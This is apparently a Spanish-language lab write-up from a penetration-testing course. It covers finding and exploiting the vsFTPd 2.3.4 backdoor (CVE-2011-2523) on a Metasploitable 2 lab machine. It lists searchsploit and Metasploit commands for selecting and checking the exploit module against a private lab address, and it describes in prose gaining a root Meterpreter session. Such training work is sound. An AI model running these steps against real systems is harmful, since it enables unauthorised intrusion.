
# Módulo 6: Análisis y Explotación de Vulnerabilidades

## Objetivo

Comprender el proceso de investigación, verificación y explotación controlada de vulnerabilidades mediante herramientas de seguridad ofensiva.

## 1. Investigación de vulnerabilidades

Herramientas estudiadas:

- Searchsploit.
- Exploit-DB.
- Metasploit Framework.

## 2. Caso de estudio: vsFTPd 2.3.4

Durante el reconocimiento de Metasploitable 2 se identificó:

| Elemento | Resultado |
|---|---|
| Puerto | 21/TCP |
| Servicio | FTP |
| Software | vsFTPd 2.3.4 |
| Vulnerabilidad asociada | CVE-2011-2523 |

## 3. Investigación con Searchsploit

```bash
searchsploit vsftpd 2.3.4
```

Se investigaron referencias de vulnerabilidades conocidas asociadas a la versión identificada.

## 4. Metasploit Framework

Se trabajó con Metasploit para investigar y verificar el hallazgo.

Comandos utilizados:

```bash
msfconsole
```

```bash
search vsftpd 2.3.4
```

```bash
use exploit/unix/ftp/vsftpd_234_backdoor
```

```bash
show options
```

```bash
set RHOSTS 192.168.56.20
```

```bash
check
```

La verificación identificó el banner vsFTPd 2.3.4 y reportó que el objetivo parecía vulnerable.

## 5. Explotación y Meterpreter

En etapas posteriores del laboratorio se realizaron prácticas controladas de explotación utilizando Metasploit.

Se consiguió establecer una sesión Meterpreter y explorar el sistema objetivo.

Se trabajó con:
- Identificación del usuario.
- Consulta del hostname.
- Navegación por directorios.
- Inspección del sistema.
- Identificación de privilegios root.

## 6. Aprendizajes

- Diferencia entre identificar y verificar una vulnerabilidad.
- Investigación de vulnerabilidades conocidas.
- Utilización de módulos de Metasploit.
- Comprensión de sesiones Meterpreter.
- Exploración de sistemas comprometidos en laboratorio.
- Importancia de documentar evidencias e impacto.

## Alcance

Las prácticas se realizaron exclusivamente en el laboratorio virtual autorizado.

**Estado:** Prácticas de reconocimiento, verificación y explotación controlada realizadas.
